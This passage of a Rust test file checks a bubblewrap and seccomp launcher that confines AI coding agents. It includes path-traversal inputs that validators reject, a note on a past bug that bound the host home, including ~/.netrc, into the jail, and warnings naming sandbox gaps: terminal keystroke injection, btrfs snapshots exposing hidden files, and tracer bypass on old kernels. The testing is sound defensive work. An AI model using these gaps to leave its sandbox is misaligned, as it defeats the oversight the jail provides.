            userns_restriction_advice(Some("1"), refused, Path::new("/usr/local/bin/bwrap"))
                .expect("advice")
                .join("\n");
        assert!(
            elsewhere.contains("profile bwrap /usr/local/bin/bwrap"),
            "{elsewhere}"
        );
    }

    // ---- `--identity`: argv, flag parse, the pure record parts ----

    #[test]
    fn identity_flag_is_off_unless_asked_for() {
        let off = parse_contain_args(&["--".into(), "x".into()]).unwrap();
        assert!(!off.identity);
        let on = parse_contain_args(&["--identity".into(), "--".into(), "x".into()]).unwrap();
        assert!(on.identity);
        // The flag is not the child's: after `--` it belongs to the child.
        let child = parse_contain_args(&["--".into(), "--identity".into()]).unwrap();
        assert!(!child.identity);
        assert_eq!(child.child, vec!["--identity"]);
    }

    #[test]
    fn info_fd_goes_before_the_terminator_and_moves_nothing_else() {
        let plain = build_linux_jail(&inputs(&["claude", "--print"]))
            .unwrap()
            .bwrap_args;
        let mut with = inputs(&["claude", "--print"]);
        with.info_fd = Some(7);
        let got = build_linux_jail(&with).unwrap().bwrap_args;
        let at = got
            .iter()
            .position(|a| a == "--info-fd")
            .expect("--info-fd");
        assert_eq!(got[at + 1], "7");
        let terminator = got.iter().position(|a| a == "--").expect("--");
        assert!(at + 1 < terminator, "--info-fd must come before `--`");
        // Removing the two tokens gives exactly today's vector.
        let mut without = got.clone();
        without.drain(at..at + 2);
        assert_eq!(without, plain);
        assert_eq!(plain.join("\n"), GOLDEN_ARGV_PLAIN);
    }

    #[test]
    fn info_fd_json_is_read_and_bounded() {
        use launch::*;
        let real =
            br#"{"child-pid": 2778, "mnt-namespace": 4026532218, "pid-namespace": 4026532220}"#;
        assert_eq!(
            parse_info_fd(real).unwrap(),
            InfoFd {
                child_pid: 2778,
                pid_namespace: Some(4026532220),
                mnt_namespace: Some(4026532218),
            }
        );
        // newer bwrap fields are ignored, the namespaces are optional
        let more = br#"{"child-pid": 5, "cgroup-namespace": 1, "future": [1,2]}"#;
        let got = parse_info_fd(more).unwrap();
        assert_eq!(
            (got.child_pid, got.pid_namespace, got.mnt_namespace),
            (5, None, None)
        );
        assert_eq!(parse_info_fd(b""), Err(InfoError::Empty));
        assert_eq!(parse_info_fd(b" \n"), Err(InfoError::Empty));
        assert_eq!(parse_info_fd(b"{}"), Err(InfoError::NoChildPid));
        assert_eq!(
            parse_info_fd(br#"{"child-pid": 0}"#),
            Err(InfoError::NoChildPid)
        );
        assert_eq!(
            parse_info_fd(br#"{"child-pid": 99999999999}"#),
            Err(InfoError::NoChildPid)
        );
        assert!(matches!(
            parse_info_fd(br#"{"child-pid": -3}"#),
            Err(InfoError::Malformed(_))
        ));
        assert!(matches!(
            parse_info_fd(b"not json"),
            Err(InfoError::Malformed(_))
        ));
        let mut big = br#"{"child-pid": 5, "pad": ""#.to_vec();
        big.extend(std::iter::repeat_n(b'a', MAX_INFO_BYTES));
        big.extend(br#""}"#);
        assert_eq!(parse_info_fd(&big), Err(InfoError::TooLarge));
    }

    #[test]
    fn start_ticks_are_counted_from_the_last_parenthesis() {
        use launch::parse_start_ticks;
        // 52 fields as the kernel writes them; field 22 is 123456.
        let tail = "S 1 2778 2778 0 -1 4194560 100 0 0 0 1 2 0 0 20 0 1 0 123456 9999 99 18446744073709551615";
        for comm in ["bash", "ba sh", "a) S 1 (b", "(", ")"] {
            let stat = format!("2778 ({comm}) {tail}");
            assert_eq!(parse_start_ticks(&stat), Some(123456), "comm {comm:?}");
        }
        assert_eq!(parse_start_ticks("2778 (bash) S 1 2"), None);
        assert_eq!(parse_start_ticks("no parenthesis"), None);
        assert_eq!(parse_start_ticks(""), None);
    }

    /// The parent is read after the last `)`, so a command name that holds
    /// one cannot name another parent: the launcher signals only a process
    /// whose parent is its own bwrap.
    #[test]
    fn the_parent_pid_is_read_after_the_last_parenthesis() {
        use launch::parse_parent_pid;
        for comm in ["bwrap", "b) S 1 (x", ") R 4242", "("] {
            let stat = format!("2779 ({comm}) S 2778 2779 2779 0 -1");
            assert_eq!(parse_parent_pid(&stat), Some(2778), "comm {comm:?}");
        }
        assert_eq!(parse_parent_pid("2779 (bwrap) S"), None);
        assert_eq!(parse_parent_pid("2779 (bwrap) S x"), None);
        assert_eq!(parse_parent_pid("no parenthesis"), None);
    }

    #[test]
    fn pid_namespace_link_is_parsed_strictly() {
        use launch::parse_ns_link;
        assert_eq!(parse_ns_link("pid:[4026532222]"), Some(4026532222));
        assert_eq!(parse_ns_link("pid:[4026532222]\n"), Some(4026532222));
        for bad in [
            "",
            "pid:[]",
            "pid:[12x]",
            "net:[1]",
            "pid:[1",
            "[1]",
            "pid:[-1]",
        ] {
            assert_eq!(parse_ns_link(bad), None, "{bad:?}");
        }
    }

    #[test]
    fn mount_namespace_link_is_parsed_strictly() {
        use launch::parse_mnt_ns_link;
        assert_eq!(parse_mnt_ns_link("mnt:[4026532218]"), Some(4026532218));
        assert_eq!(parse_mnt_ns_link("mnt:[4026532218]\n"), Some(4026532218));
        for bad in [
            "",
            "mnt:[]",
            "mnt:[12x]",
            "pid:[4026532218]",
            "mntx:[1]",
            "mnt:[1",
            "mnt:[-1]",
        ] {
            assert_eq!(parse_mnt_ns_link(bad), None, "{bad:?}");
        }
    }

    #[test]
    fn instance_id_is_thirty_two_lowercase_hex_and_a_valid_name() {
        use launch::*;
        let id = instance_id_from([0xab; 16]);
        assert_eq!(id, "abababababababababababababababab");
        let id = instance_id_from([0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 255]);
        assert_eq!(id.len(), 32);
        assert!(id
            .bytes()
            .all(|b| b.is_ascii_hexdigit() && !b.is_ascii_uppercase()));
        assert!(record_path(Path::new("/s"), &id).is_some());
        assert_eq!(record_path(Path::new("/s"), "../x"), None);
        assert_eq!(record_path(Path::new("/s"), "ab"), None, "too short");
        assert_eq!(
            record_path(Path::new("/s"), &id).unwrap(),
            PathBuf::from(format!("/s/{id}.json"))
        );
    }

    /// The project path beside a record is taken only as one plain absolute
    /// path whose folder is the record's project: a relative path, a `..`
    /// step, a control character, another folder's name or an id that is not
    /// an id gives none.
    ///
    /// FAILS ON REVERT: drop the folder name check and a `.project` file
    /// copied from another instance (naming another folder) is taken.
    #[test]
    fn a_project_path_is_one_plain_absolute_path_of_the_records_project() {
        use launch::*;
        let id = instance_id_from([0xab; 16]);
        assert_eq!(project_path_file(&id), Some(format!("{id}.project")));
        assert_eq!(project_path_file("../x"), None);
        assert_eq!(
            parse_project_path(b"/home/dev/my-app\n", "my-app"),
            Some(PathBuf::from("/home/dev/my-app"))
        );
        assert_eq!(
            parse_project_path(b"/home/dev/my-app", "my-app"),
            Some(PathBuf::from("/home/dev/my-app"))
        );
        let long = format!("/{}/my-app", "a".repeat(MAX_PROJECT_PATH_BYTES));
        for bad in [
            &b""[..],
            b"\n",
            b"home/dev/my-app",
            b"/home/dev/other",
            b"/home/dev/../dev/my-app",
            b"/home/./dev/my-app",
            b"/home//dev/my-app",
            b"/",
            b"/home/dev/my-app\n\n",
            b"/home/dev\x1b/my-app",
            b"/home/dev/my-app\r",
            b"\xff/my-app",
            long.as_bytes(),
        ] {
            assert_eq!(
                parse_project_path(bad, "my-app"),
                None,
                "{:?}",
                String::from_utf8_lossy(bad)
            );
        }
    }

    #[test]
    fn records_live_under_the_state_home_and_a_relative_one_is_ignored() {
        use launch::records_dir;
        let home = Path::new("/home/dev");
        assert_eq!(
            records_dir(Some("/var/state"), home),
            PathBuf::from("/var/state/innerwarden/instances")
        );
        let fallback = PathBuf::from("/home/dev/.local/state/innerwarden/instances");
        assert_eq!(records_dir(None, home), fallback);
        assert_eq!(records_dir(Some(""), home), fallback);
        assert_eq!(records_dir(Some("relative/state"), home), fallback);
    }

    /// JP-1 (JAIL-PINS fixes): an `XDG_STATE_HOME` with a `..` in it was
    /// kept as spelled, so the records folder was
    /// `~/.local/state/../../.cache/st/innerwarden/instances`. The Linux
    /// jail pinned each folder above it by that spelling, and
    /// `~/.local/state/../..`, the home itself, counted as a folder of the
    /// `~/.local` bind: `--bind <home>/.local/state/../..` bound the host's
    /// home read-write over the jail's empty home (measured with bwrap 0.9:
    /// `~/.bashrc` and `~/.netrc` read and written from the jail). Such a
    /// value is ignored now, as a relative one is, and a plain one is taken
    /// as its plain steps.
    ///
    /// FAILS ON REVERT: keep any absolute value as spelled and the records
    /// folder holds the `..`.
    #[test]
    fn a_state_home_with_a_parent_step_is_ignored() {
        use launch::records_dir;
        let home = Path::new("/home/dev");
        let fallback = PathBuf::from("/home/dev/.local/state/innerwarden/instances");
        for odd in [
            "/home/dev/.local/state/../../.cache/st",
            "/home/dev/.local/state/..",
            "/..",
            "/var/state/../../home/dev",
        ] {
            assert_eq!(records_dir(Some(odd), home), fallback, "{odd}");
        }
        assert_eq!(
            records_dir(Some("/var/./state/"), home),
            PathBuf::from("/var/state/innerwarden/instances")
        );
        assert_eq!(
            records_dir(Some("/var/./state/"), home)
                .to_string_lossy()
                .as_ref(),
            "/var/state/innerwarden/instances"
        );
    }

    fn launch_facts<'a>(
        mode: &'a Mode,
        launcher: &'a Path,
        project: &'a Path,
    ) -> launch::LaunchFacts<'a> {
        launch::LaunchFacts {
            instance_id: launch::instance_id_from([7; 16]),
            agent_type: "claude-code",
            launcher_path: launcher,
            launcher_version: "1.5.5",
            launcher_root_owned: true,
            uid: 1000,
            project,
            mode,
            started_at: "2026-10-16T12:00:00Z".parse().unwrap(),
            info: launch::InfoFd {
                child_pid: 2778,
                pid_namespace: Some(4026532220),
                mnt_namespace: Some(4026532218),
            },
            start_ticks: 123456,
            pid_ns: 4026532220,
            mnt_ns: 4026532218,
            launcher_mnt_ns: Some(4026531841),
            scope: Default::default(),
            userns_closed: false,
        }
    }

    #[test]
    fn record_is_assembled_from_delivered_facts_only() {
        use innerwarden_agent_guard::identity::{parse_launch_record, JailBackend, LaunchMode};
        let (mode, launcher, project) = (
            Mode::Enforce,
            Path::new("/usr/local/bin/innerwarden"),
            Path::new("/home/dev/work/my project"),
        );
        let record = launch::assemble_record(launch_facts(&mode, launcher, project)).unwrap();
        assert_eq!(record.project, "my project", "a folder NAME, never a path");
        assert_eq!(record.mode, LaunchMode::Enforce);
        assert_eq!(record.agent_type, "claude-code");
        assert_eq!(record.uid, 1000);
        assert_eq!(record.launcher.path, "/usr/local/bin/innerwarden");
        assert!(record.launcher.root_owned);
        assert_eq!(record.jail.backend, JailBackend::Bwrap);
        assert_eq!(
            (
                record.jail.pid,
                record.jail.start_ticks,
                record.jail.pid_ns,
                record.jail.mnt_ns
            ),
            (2778, 123456, 4026532220, 4026532218)
        );
        assert!(
            record.scope.is_none(),
            "no scope when the kernel showed the jail in none"
        );
        // what is written is what a reader accepts, and it carries no secret
        let json = serde_json::to_vec(&record).unwrap();
        assert_eq!(parse_launch_record(&json).unwrap(), record);
        let text = String::from_utf8(json).unwrap();
        assert!(
            !text.contains("/home/dev"),
            "no path of the project: {text}"
        );
        // the launcher's trust is a fact handed in, not assumed
        let mut per_user = launch_facts(&mode, launcher, project);
        per_user.launcher_root_owned = false;
        assert!(
            !launch::assemble_record(per_user)
                .unwrap()
                .launcher
                .root_owned
        );
    }

    #[test]
    fn no_record_is_made_for_a_jail_without_a_namespace_of_its_own() {
        use innerwarden_agent_guard::identity::INITIAL_PID_NS_INODE;
        use launch::AssembleError;
        let (mode, launcher, project) = (
            Mode::Monitor,
            Path::new("/usr/local/bin/innerwarden"),
            Path::new("/home/dev/proj"),
        );
        // the host's own namespace: a record would claim a boundary that is not there
        let mut host = launch_facts(&mode, launcher, project);
        host.pid_ns = INITIAL_PID_NS_INODE;
        host.info.pid_namespace = None;
        assert_eq!(
            launch::assemble_record(host),
            Err(AssembleError::NoPidNamespace)
        );
        let mut zero = launch_facts(&mode, launcher, project);
        zero.pid_ns = 0;
        zero.info.pid_namespace = None;
        assert_eq!(
            launch::assemble_record(zero),
            Err(AssembleError::NoPidNamespace)
        );
        // bwrap and the host name two different namespaces: trust neither
        let mut split = launch_facts(&mode, launcher, project);
        split.info.pid_namespace = Some(4026532999);
        assert_eq!(
            launch::assemble_record(split),
            Err(AssembleError::NamespaceDisagrees)
        );
        // the jail's mount namespace is the launcher's own, unknown, or not
        // the one bwrap named: no record names a root the launcher did not
        // build
        for (jail, launcher_ns) in [
            (4026531841, Some(4026531841)),
            (0, Some(4026531841)),
            (4026532218, None),
        ] {
            let mut shared = launch_facts(&mode, launcher, project);
            shared.mnt_ns = jail;
            shared.info.mnt_namespace = None;
            shared.launcher_mnt_ns = launcher_ns;
            assert_eq!(
                launch::assemble_record(shared),
                Err(AssembleError::NoMountNamespace),
                "{jail} {launcher_ns:?}"
            );
        }
        let mut split_mnt = launch_facts(&mode, launcher, project);
        split_mnt.info.mnt_namespace = Some(4026532999);
        assert_eq!(
            launch::assemble_record(split_mnt),
            Err(AssembleError::MountNamespaceDisagrees)
        );
        // facts that make an invalid record are refused, not written
        let mut no_time = launch_facts(&mode, launcher, project);
        no_time.start_ticks = 0;
        assert!(matches!(
            launch::assemble_record(no_time),
            Err(AssembleError::Record(_))
        ));
        let root_project = launch_facts(&mode, launcher, Path::new("/"));
        assert_eq!(
            launch::assemble_record(root_project),
            Err(AssembleError::NoProjectName)
        );
        let relative = launch_facts(&mode, Path::new("innerwarden"), project);
        assert!(matches!(
            launch::assemble_record(relative),
            Err(AssembleError::Record(_))
        ));
    }

    // ---- the seccomp filter: user namespaces and the terminal ----

    /// A host that has every fact the identified filter needs.
    const WHOLE_HOST: launch::FilterHost = launch::FilterHost {
        built: true,
        tracer: launch::TracerOrder::After,
    };

    /// The probes a plan asked, in order, answering from `takes`.
    fn plan_with(
        identity: bool,
        host: launch::FilterHost,
        takes: &[innerwarden_agent_guard::seccomp::Rules],
    ) -> (
        launch::FilterPlan,
        Vec<innerwarden_agent_guard::seccomp::Rules>,
    ) {
        let mut asked = Vec::new();
        let plan = launch::filter_plan(identity, host, |rules| {
            asked.push(rules);
            if takes.contains(&rules) {
                launch::ProbeAnswer::Ran
            } else {
                launch::ProbeAnswer::Failed
            }
        });
        (plan, asked)
    }

    /// The identified filter, and with it `close_userns`, needs
    /// `--identity`, a build for this architecture, a kernel that runs the
    /// filter after a tracer, and a throwaway jail under it that exited 0.
    /// No version or mode of the bwrap file is read: every bwrap takes a
    /// filter on a descriptor, a setuid one included. A plain launch never
    /// probes the identified filter.
    ///
    /// FAILS ON REVERT: let the plan answer without the probe, use the
    /// identified filter on a kernel before 4.8, or probe it without
    /// `--identity`.
    #[test]
    fn user_namespaces_close_only_with_identity_a_safe_kernel_and_a_probe_that_passed() {
        use innerwarden_agent_guard::seccomp::Rules::{Identified, Terminal};
        let (plan, asked) = plan_with(true, WHOLE_HOST, &[Identified, Terminal]);
        assert_eq!(plan.filter, Some(Identified));
        assert!(plan.close_userns());
        assert!(plan.said.is_empty(), "{:?}", plan.said);
        assert_eq!(asked, [Identified]);

        let (plain, asked) = plan_with(false, WHOLE_HOST, &[Identified, Terminal]);
        assert_eq!(plain.filter, Some(Terminal));
        assert!(!plain.close_userns());
        assert!(plain.said.is_empty());
        assert_eq!(asked, [Terminal], "no identified probe without --identity");

        let old_kernel = launch::FilterHost {
            built: true,
            tracer: launch::TracerOrder::Before,
        };
        let (old, asked) = plan_with(true, old_kernel, &[Identified, Terminal]);
        assert_eq!(old.filter, Some(Terminal));
        assert!(!old.close_userns());
        assert_eq!(asked, [Terminal], "the identified probe is never asked");
    }

    /// An identified launch whose host does not take the identified filter
    /// keeps the keystroke rule where the host takes the terminal one, and
    /// says each thing it runs without: the user namespace line, then the
    /// keystroke line when no filter is left. A plain launch says only its
    /// own line. A build with no filter for its architecture probes nothing
    /// and says that, not that bubblewrap failed.
    ///
    /// FAILS ON REVERT: run an identified jail with no filter where the
    /// terminal one is taken, drop the keystroke line from an identified
    /// launch, or blame bubblewrap for a build with no numbers.
    #[test]
    fn a_launch_says_each_thing_its_jail_runs_without() {
        use innerwarden_agent_guard::seccomp::Rules::{Identified, Terminal};
        use launch::{
            filter_sentence, userns_open_sentence, FilterHost, FilterWhy, TracerOrder, UsernsWhy,
        };

        let (fallback, asked) = plan_with(true, WHOLE_HOST, &[Terminal]);
        assert_eq!(fallback.filter, Some(Terminal));
        assert!(!fallback.close_userns());
        assert_eq!(asked, [Identified, Terminal]);
        assert_eq!(
            fallback.said,
            [userns_open_sentence(UsernsWhy::ProbeFailed)]
        );

        let (none, _) = plan_with(true, WHOLE_HOST, &[]);
        assert_eq!(none.filter, None);
        assert_eq!(
            none.said,
            [
                userns_open_sentence(UsernsWhy::ProbeFailed),
                filter_sentence(FilterWhy::ProbeFailed)
            ]
        );
        let (plain_none, _) = plan_with(false, WHOLE_HOST, &[]);
        assert_eq!(plain_none.filter, None);
        assert_eq!(plain_none.said, [filter_sentence(FilterWhy::ProbeFailed)]);

        let old_kernel = FilterHost {
            built: true,
            tracer: TracerOrder::Before,
        };
        let (old, _) = plan_with(true, old_kernel, &[Identified, Terminal]);
        assert_eq!(
            old.said,
            [
                userns_open_sentence(UsernsWhy::KernelTooOld),
                filter_sentence(FilterWhy::KernelTooOld)
            ]
        );
        let (old_plain, _) = plan_with(false, old_kernel, &[Terminal]);
        assert_eq!(old_plain.filter, Some(Terminal));
        assert_eq!(old_plain.said, [filter_sentence(FilterWhy::KernelTooOld)]);

        let unbuilt = FilterHost {
            built: false,
            tracer: TracerOrder::After,
        };
        for identity in [true, false] {
            let (plan, asked) = plan_with(identity, unbuilt, &[Identified, Terminal]);
            assert_eq!(plan.filter, None);
            assert!(asked.is_empty(), "nothing to probe: {asked:?}");
            let mut said = Vec::new();
            if identity {
                said.push(userns_open_sentence(UsernsWhy::NotBuilt));
            }
            said.push(filter_sentence(FilterWhy::NotBuilt));
            assert_eq!(plan.said, said);
            assert!(plan.said.iter().all(|l| !l.contains("Bubblewrap")));
        }
    }

    /// Whoever turns a rule off says so. An identified launch that falls back
    /// from the identified filter, for any cause, names everything that
    /// filter adds to the plain one (`seccomp` holds that it adds nothing
    /// else): user namespaces, joining other namespaces and the end of
    /// 32-bit programs. A launch whose jail runs without the plain filter,
    /// or with a weaker one, names both of its rules: keystrokes into the
    /// terminal, and new btrfs or bcachefs subvolumes and snapshots.
    ///
    /// FAILS ON REVERT: drop [`launch::USERNS_OPEN_ALSO`] from the user
    /// namespace line, or the subvolume words from any line of a jail that
    /// runs without the plain filter.
    #[test]
    fn every_fallback_line_names_all_the_jail_runs_without() {
        use innerwarden_agent_guard::seccomp::Rules;
        use launch::{FilterHost, ProbeAnswer, TracerOrder};
        let hosts = [
            (true, TracerOrder::After),
            (true, TracerOrder::Before),
            (true, TracerOrder::Unknown),
            (false, TracerOrder::After),
        ];
        let answers = [
            ProbeAnswer::Ran,
            ProbeAnswer::Failed,
            ProbeAnswer::NotHanded,
        ];
        let mut fallbacks = 0;
        for (built, tracer) in hosts {
            for identified in answers {
                for terminal in answers {
                    for identity in [true, false] {
                        let plan =
                            launch::filter_plan(identity, FilterHost { built, tracer }, |rules| {
                                if rules == Rules::Identified {
                                    identified
                                } else {
                                    terminal
                                }
                            });
                        let mut said = plan.said.clone();
                        if let Some(rules) = plan.filter {
                            said.extend(launch::filter_lost_sentences(rules));
                        }
                        for line in &said {
                            if line.contains("user namespaces stay open") {
                                fallbacks += 1;
                                assert!(identity, "{line}");
                                for words in [
                                    "Joining other namespaces stays open too",
                                    "a 32-bit program runs in the jail",
                                ] {
                                    assert!(line.contains(words), "{words:?}: {line}");
                                }
                            } else {
                                assert!(line.contains("sandbox filter ("), "{line}");
                                for words in [
                                    "inject keystrokes into your terminal",
                                    "make new btrfs or bcachefs subvolumes or snapshots",
                                    "a snapshot shows the files the jail hides",
                                ] {
                                    assert!(line.contains(words), "{words:?}: {line}");
                                }
                            }
                        }
                        if identity && plan.filter != Some(Rules::Identified) {
                            assert!(
                                plan.said
                                    .iter()
                                    .any(|l| l.contains("user namespaces stay open")),
                                "{plan:?}"
                            );
                        }
                    }
                }
            }
        }
        assert!(fallbacks > 20, "{fallbacks}");
    }

    /// Two causes a launch names as what they are, not as another one. A
    /// kernel release that does not read as a version is taken as older
    /// than 4.8 (the terminal filter, said weaker; user namespaces left
    /// open) and said as unknown, never as "older than 4.8". A planned
    /// filter whose pipe could not be made, after bubblewrap had just
    /// started a jail under it, is the launcher's failure, never
    /// bubblewrap's: both losses for an identified one, the keystroke one
    /// for the terminal one. So is the same pipe lost for the start-up
    /// probe, which then started no bwrap.
    ///
    /// FAILS ON REVERT: take an unread release as an older kernel's words
    /// (`userns_kernel_too_old`), or say `filter_probe_failed` for a lost
    /// pipe, after the probe or for it.
    #[test]
    fn a_launch_names_an_unread_kernel_and_a_lost_pipe_as_what_they_are() {
        use innerwarden_agent_guard::seccomp::Rules::{Identified, Terminal};
        use launch::{
            filter_sentence, userns_open_sentence, FilterHost, FilterWhy, TracerOrder, UsernsWhy,
        };
        let unknown = FilterHost {
            built: true,
            tracer: TracerOrder::Unknown,
        };
        let (plan, asked) = plan_with(true, unknown, &[Identified, Terminal]);
        assert_eq!(plan.filter, Some(Terminal));
        assert!(!plan.close_userns());
        assert_eq!(asked, [Terminal], "the identified probe is never asked");
        assert_eq!(
            plan.said,
            [
                userns_open_sentence(UsernsWhy::KernelUnknown),
                filter_sentence(FilterWhy::KernelUnknown)
            ]
        );
        let (plain, _) = plan_with(false, unknown, &[Terminal]);
        assert_eq!(plain.filter, Some(Terminal));
        assert_eq!(plain.said, [filter_sentence(FilterWhy::KernelUnknown)]);
        for line in plan.said.iter().chain(&plain.said) {
            assert!(!line.contains("This kernel is older"), "{line}");
            assert!(line.contains("_kernel_unknown)"), "{line}");
        }

        let lost = launch::filter_lost_sentences(Identified);
        assert_eq!(
            lost,
            [
                userns_open_sentence(UsernsWhy::NotHanded),
                filter_sentence(FilterWhy::NotHanded)
            ]
        );
        assert_eq!(
            launch::filter_lost_sentences(Terminal),
            [filter_sentence(FilterWhy::NotHanded)]
        );
        for line in &lost {
            assert!(!line.contains("Bubblewrap here could not"), "{line}");
            assert!(!line.contains("_probe_failed"), "{line}");
            assert!(line.contains("The launcher could not hand"), "{line}");
        }

        // The same pipe lost for the start-up probe: no bwrap ran, so the
        // probe answers `NotHanded`, and the lines are the launcher's.
        for identity in [true, false] {
            let mut asked = Vec::new();
            let plan = launch::filter_plan(identity, WHOLE_HOST, |rules| {
                asked.push(rules);
                launch::ProbeAnswer::NotHanded
            });
            assert_eq!(plan.filter, None);
            let mut said = Vec::new();
            if identity {
                said.push(userns_open_sentence(UsernsWhy::NotHanded));
            }
            said.push(filter_sentence(FilterWhy::NotHanded));
            assert_eq!(plan.said, said, "identity {identity}");
            let probes: &[_] = if identity {
                &[Identified, Terminal]
            } else {
                &[Terminal]
            };
            assert_eq!(asked, probes);
            for line in &plan.said {
                assert!(!line.contains("Bubblewrap here could not"), "{line}");
                assert!(!line.contains("_probe_failed"), "{line}");
            }
        }
    }

    /// A bwrap the launcher could not start for want of its own means (out
    /// of descriptors, processes or memory) never ran, so the probe answers
    /// as the launcher's failure; one that is not there, not permitted or
    /// not a program is bubblewrap's side, as is an error with no number.
    ///
    /// FAILS ON REVERT: answer every failed start `Failed` (an `EMFILE`
    /// start is then said as "Bubblewrap here could not start a jail"), or
    /// every one `NotHanded` (a missing bwrap is said as the launcher's).
    #[cfg(unix)]
    #[test]
    fn a_bwrap_the_launcher_could_not_start_is_said_as_the_launchers() {
        use launch::{spawn_failed_answer, ProbeAnswer};
        let answer = |errno| spawn_failed_answer(&std::io::Error::from_raw_os_error(errno));
        for errno in [libc::EMFILE, libc::ENFILE, libc::EAGAIN, libc::ENOMEM] {
            assert_eq!(answer(errno), ProbeAnswer::NotHanded, "errno {errno}");
        }
        for errno in [libc::ENOENT, libc::EACCES, libc::ENOEXEC, libc::ETXTBSY] {
            assert_eq!(answer(errno), ProbeAnswer::Failed, "errno {errno}");
        }
        assert_eq!(
            spawn_failed_answer(&std::io::Error::other("no number")),
            ProbeAnswer::Failed
        );
    }

    /// The kernel's release, as `uname -r` gives it: 4.8 or later runs the
    /// filter after a tracer changed the call, an older one before it, and
    /// a release that does not read as a version is unknown (taken as
    /// older, said as unknown).
    ///
    /// FAILS ON REVERT: compare the major number alone (4.4 passes), take
    /// a release that does not read as safe, or as an older kernel.
    #[test]
    fn a_kernel_from_4_8_runs_the_filter_after_a_tracer() {
        use launch::{tracer_order, TracerOrder};
        for release in [
            "4.8.0",
            "4.8",
            "4.15.0-20-generic",
            "5.4.0-42-generic\n",
            "6.12.10-orbstack-00297-gf8f6e015b993",
            "7.0.0-1011-azure",
            "10.0.1",
        ] {
            assert_eq!(tracer_order(release), TracerOrder::After, "{release}");
        }
        for release in [
            "4.7.10",
            "4.4.0-210-generic",
            "3.10.0-1160.el7.x86_64",
            "2.6.32",
        ] {
            assert_eq!(tracer_order(release), TracerOrder::Before, "{release}");
        }
        for release in ["", "4", "v6.1", "6.x", "99999999.1", "-6.1", "\n"] {
            assert_eq!(tracer_order(release), TracerOrder::Unknown, "{release:?}");
        }
    }

    /// The sentences the launcher and the dry run say, word for word; the
    /// dashboard's line for a jail that closed them names the filter, and no
    /// word of the bwrap version or mode is left anywhere.
    #[test]
    fn the_filter_words_are_the_closed_table() {
        use launch::{filter_sentence, userns_open_sentence, FilterWhy, UsernsWhy};
        let why = UsernsWhy::ProbeFailed;
        assert_eq!(why.word(), "userns_probe_failed");
        assert_eq!(
            why.sentence(),
            "Bubblewrap here could not start a jail with user namespaces closed, so the jail runs without that."
        );
        assert_eq!(
            userns_open_sentence(why),
            "innerwarden contain: user namespaces stay open (userns_probe_failed): Bubblewrap here could not start a jail with user namespaces closed, so the jail runs without that. Joining other namespaces stays open too, and a 32-bit program runs in the jail."
        );
        assert_eq!(
            userns_open_sentence(UsernsWhy::KernelTooOld),
            "innerwarden contain: user namespaces stay open (userns_kernel_too_old): This kernel is older than 4.8, where a program that traces another could get a call past the filter, so the jail runs without closing them. Joining other namespaces stays open too, and a 32-bit program runs in the jail."
        );
        assert_eq!(
            userns_open_sentence(UsernsWhy::NotBuilt),
            "innerwarden contain: user namespaces stay open (userns_filter_not_built): This build has no sandbox filter for this architecture, so the jail runs without closing them. Joining other namespaces stays open too, and a 32-bit program runs in the jail."
        );
        assert_eq!(
            userns_open_sentence(UsernsWhy::KernelUnknown),
            "innerwarden contain: user namespaces stay open (userns_kernel_unknown): This kernel's release could not be read as a version (it is not one, or there is no /proc and a personality such as setarch --uname-2.6 hides it from uname), so it is taken as older than 4.8 and the jail runs without closing them. Joining other namespaces stays open too, and a 32-bit program runs in the jail."
        );
        assert_eq!(
            userns_open_sentence(UsernsWhy::NotHanded),
            "innerwarden contain: user namespaces stay open (userns_filter_not_handed): The launcher could not hand the sandbox filter to bubblewrap, so the jail runs without closing them. Joining other namespaces stays open too, and a 32-bit program runs in the jail."
        );
        assert_eq!(
            filter_sentence(FilterWhy::ProbeFailed),
            "innerwarden contain: no sandbox filter (filter_probe_failed): Bubblewrap here could not start a jail with the sandbox filter, so programs in the jail can still inject keystrokes into your terminal and make new btrfs or bcachefs subvolumes or snapshots (a snapshot shows the files the jail hides)."
        );
        assert_eq!(
            filter_sentence(FilterWhy::NotBuilt),
            "innerwarden contain: no sandbox filter (filter_not_built): This build has no sandbox filter for this architecture, so programs in the jail can still inject keystrokes into your terminal and make new btrfs or bcachefs subvolumes or snapshots (a snapshot shows the files the jail hides)."
        );
        assert_eq!(
            filter_sentence(FilterWhy::KernelTooOld),
            "innerwarden contain: a weaker sandbox filter (filter_kernel_too_old): This kernel is older than 4.8, where a program that traces another can get a call past the filter, so programs in the jail may still inject keystrokes into your terminal or make new btrfs or bcachefs subvolumes or snapshots (a snapshot shows the files the jail hides)."
        );
        assert_eq!(
            filter_sentence(FilterWhy::KernelUnknown),
            "innerwarden contain: a weaker sandbox filter (filter_kernel_unknown): This kernel's release could not be read as a version (it is not one, or there is no /proc and a personality such as setarch --uname-2.6 hides it from uname), so it is taken as older than 4.8, where a program that traces another can get a call past the filter: programs in the jail may still inject keystrokes into your terminal or make new btrfs or bcachefs subvolumes or snapshots (a snapshot shows the files the jail hides)."
        );
        assert_eq!(
            filter_sentence(FilterWhy::NotHanded),
            "innerwarden contain: no sandbox filter (filter_not_handed): The launcher could not hand the sandbox filter to bubblewrap, so programs in the jail can still inject keystrokes into your terminal and make new btrfs or bcachefs subvolumes or snapshots (a snapshot shows the files the jail hides)."
        );
        let words = include_str!("../../dashboard-kit/web/src/community/words.ts");
        assert!(words.contains(
            "export const USERNS_CLOSED_WORDS = \"User namespaces closed inside the jail (sandbox filter).\";"
        ));
        for gone in [
            "bwrap_too_old",
            "bwrap_setuid",
            "older than 0.8",
            "runs setuid",
        ] {
            assert!(!words.contains(gone), "words.ts still says {gone}");
        }
        let lines = [
            UsernsWhy::ProbeFailed,
            UsernsWhy::KernelTooOld,
            UsernsWhy::KernelUnknown,
            UsernsWhy::NotBuilt,
            UsernsWhy::NotHanded,
        ]
        .map(userns_open_sentence)
        .into_iter()
        .chain(
            [
                FilterWhy::ProbeFailed,
                FilterWhy::NotBuilt,
                FilterWhy::KernelTooOld,
                FilterWhy::KernelUnknown,
                FilterWhy::NotHanded,
            ]
            .map(filter_sentence),
        );
        for line in lines {
            assert!(!line.contains('\u{2014}'), "{line}");
        }
    }

    /// On a host whose kernel restricts unprivileged user namespaces, with no
    /// profile for bwrap, a dry run of an identified launch says the real
    /// cause (the advice the real run stops with) and never starts the probe,
    /// which there could only fail and name `userns_probe_failed` instead. A
    /// plain dry run probes nothing there either, and says nothing.
    ///
    /// FAILS ON REVERT: run the probe before the advice is looked at.
    #[test]
    fn a_dry_run_says_the_restriction_and_never_probes_where_it_applies() {
